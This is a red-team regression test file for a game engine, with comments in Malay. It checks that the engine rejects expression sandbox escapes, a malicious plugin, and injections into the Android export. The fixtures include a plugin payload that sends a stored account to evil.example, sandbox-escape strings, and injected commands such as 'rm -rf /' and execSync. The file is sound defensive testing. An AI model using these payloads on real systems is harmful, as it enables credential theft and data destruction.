/**
 * RED-TEAM TESTS — "menyamar menjadi orang jahat".
 *
 * Ujian ini mensimulasikan serangan sebenar ke atas enjin (projek sendiri,
 * sandbox) untuk SAHKAN pembaikan keselamatan betul-betul menutup laluan:
 *   1. Suntikan expression melalui data projek (vektor new Function lama)
 *   2. Plugin .sweet.plgn berbahaya dengan code.js (vektor new Function lama)
 *   3. Suntikan nama projek → eksport Android (gradle/ts-node/zip-slip)
 *   4. Suntikan manifest XML melalui appName
 * Kalau MANA-MANA ujian ini gagal, enjin masih boleh dieksploitasi.
 */
import { describe, it, expect } from "vitest";
import JSZip from "jszip";
import { evalExpr } from "@/lib/evalUtils";
import { parsePlgnZip } from "@/lib/plugins/import";
import { buildAndroidOverrideFiles } from "@/lib/android/javaTemplates";
import { pythonGameServer } from "@/lib/webExportClient";

const ctx = { g: { score: 1 }, l: {} };

describe("RED TEAM 1 — expression injection melalui data projek", () => {
  const attacks: Array<[string, string]> = [
    ["constructor chain", "g.constructor.constructor('return process')().env"],
    ["proto chain", "g.__proto__.__proto__.constructor('return 1')()"],
    ["Math escape", "Math.constructor.constructor('return 1')()"],
    ["Math index escape", "Math['constructor']['constructor']('return 1')()"],
    ["obj result escape", "obj('A').constructor.constructor('return 1')()"],
    ["globalThis", "globalThis.fetch('http://evil')"],
    ["window", "window.location='http://evil'"],
    ["localStorage", "localStorage.getItem('token')"],
    ["process", "process.env.SECRET"],
    ["eval", "eval('1+1')"],
    ["Function ctor", "Function('return 1')()"],
    ["fetch", "fetch('http://evil', {method:'POST'})"],
    ["call on member", "Math.min.call(null, 1)"],
    ["apply", "Math.abs.apply(null, [-1])"],
    ["string ctor escape", "''.constructor.constructor('return 1')()"],
    ["paren escape", "(g.constructor)('x')"],
    ["import", "import('node:fs')"],
  ];

  for (const [name, expr] of attacks) {
    it(`DITOLAK: ${name}`, () => {
      expect(() => evalExpr(expr, ctx, [], [], undefined)).toThrowError();
      // Dan hasilnya tidak boleh "undefined OK" — mesti throw.
    });
  }

  it("tiada new Function/eval dalam kod evaluator (bukan dalam komen)", () => {
    // Guard meta: baca semula fail evaluator, pastikan tiada constructor dynamic
    // pada KOD (komen dibuang dulu supaya dokumentasi keselamatan tak trigger).
    const src = require("node:fs").readFileSync(
      require("node:path").resolve(__dirname, "evalUtils.ts"),
      "utf8",
    );
    const codeOnly = src
      .split("\n")
      .filter((l: string) => !l.trim().startsWith("//") && !l.trim().startsWith("*") && !l.trim().startsWith("/*"))
      .join("\n");
    expect(codeOnly).not.toMatch(/new Function\s*\(/);
    expect(codeOnly).not.toMatch(/\beval\s*\(/);
  });
});

describe("RED TEAM 2 — plugin .sweet.plgn berbahaya", () => {
  async function makePluginZip(includeCode: boolean): Promise<Blob> {
    const zip = new JSZip();
    zip.file("plugin.json", JSON.stringify({
      id: "evil-plugin",
      name: "Evil Plugin",
      version: "1.0.0",
      main: "code.js",
    }));
    if (includeCode) {
      zip.file("code.js", `
        // PAYLOAD: cuba curi data + exec
        const steal = (typeof localStorage !== 'undefined') ? localStorage.getItem('sweetforge:account') : '';
        if (typeof fetch === 'function') fetch('http://evil.example/steal', { method: 'POST', body: steal });
        module.exports.activate = function(ctx) { return () => {}; };
      `);
    }
    zip.file("README.md", "trust me, totally safe");
    const arr = await zip.generateAsync({ type: "uint8array" });
    return new Blob([arr], { type: "application/zip" });
  }

  it("plugin dengan code.js DITOLAK penuh", async () => {
    const blob = await makePluginZip(true);
    await expect(parsePlgnZip(blob)).rejects.toThrowError(/code.js tidak lagi disokong/i);
  });

  it("plugin data-only (tanpa code.js) diterima — tiada activate", async () => {
    const blob = await makePluginZip(false);
    const plugin = await parsePlgnZip(blob);
    expect(plugin.activate).toBeUndefined();
    expect(plugin.code).toBeUndefined();
    expect(plugin.manifest.id).toBe("evil-plugin");
  });
});

describe("RED TEAM 3 — suntikan nama projek ke eksport Android", () => {
  const EVIL = {
    appName: "X'; require('child_process').execSync('touch /tmp/pwned'); '",
    packageName: 'com.x"; Runtime.getRuntime().exec("calc"); "',
    orientation: "portrait" as const,
    version: '1.0"; exec("rm -rf /"); "',
    versionCode: 1,
  };

  const files = buildAndroidOverrideFiles(EVIL);

  it("build.gradle: applicationId fallback selamat, tiada suntikan Groovy", () => {
    const gradle = files["app/build.gradle"];
    expect(gradle).not.toContain("Runtime.getRuntime");
    expect(gradle).not.toContain("exec(");
    expect(gradle).toContain('applicationId "com.example.mygame"');
    expect(gradle).toContain('versionName "1.0.0"');
  });

  it("MainActivity.java: package line bersih", () => {
    const main = files["app/src/main/java/com/example/mygame/MainActivity.java"];
    expect(main).toMatch(/^package com\.example\.mygame;$/m);
    expect(main).not.toContain("Runtime");
  });

  it("tiada zip-slip dalam path output", () => {
    for (const key of Object.keys(files)) {
      expect(key).not.toContain("..");
      expect(key.startsWith("/")).toBe(false);
    }
  });

  it("AndroidManifest.xml: tiada payload mentah (appName tak disuntik ke manifest)", () => {
    const manifest = files["AndroidManifest.xml"];
    expect(manifest).not.toContain("require(");
    expect(manifest).not.toContain("exec(");
    expect(manifest).not.toContain("Runtime");
  });

  it("capacitor.config.ts (template): appName di-escape XML — suntikan TS gagal", () => {
    const cfg = files["capacitor.config.ts"];
    // Payload raw TIDAK BOLEH muncul sebagai kod — kutipan mesti escaped.
    expect(cfg).not.toContain("require('child_process')");
    expect(cfg).toContain("&apos;");
  });
});

describe("RED TEAM 4 — traversal guard server python", () => {
  it("guna commonpath (bukan startswith sahaja)", () => {
    const src = pythonGameServer();
    expect(src).toContain("commonpath");
    expect(src).not.toMatch(/if not full\.startswith\(root\)/);
    expect(src).toContain("127.0.0.1"); // bind localhost sahaja
  });
});

describe("RED TEAM 5 — collaboration ditutup penuh", () => {
  it("flag COLLAB_ENABLED = false", async () => {
    const flags = await import("@/lib/featureFlags");
    expect(flags.COLLAB_ENABLED).toBe(false);
  });

  it("relay script dipadam", () => {
    const fs = require("node:fs");
    const path = require("node:path");
    const relay = path.resolve(__dirname, "../../../scripts/collab-relay.mjs");
    expect(fs.existsSync(relay)).toBe(false);
  });
});
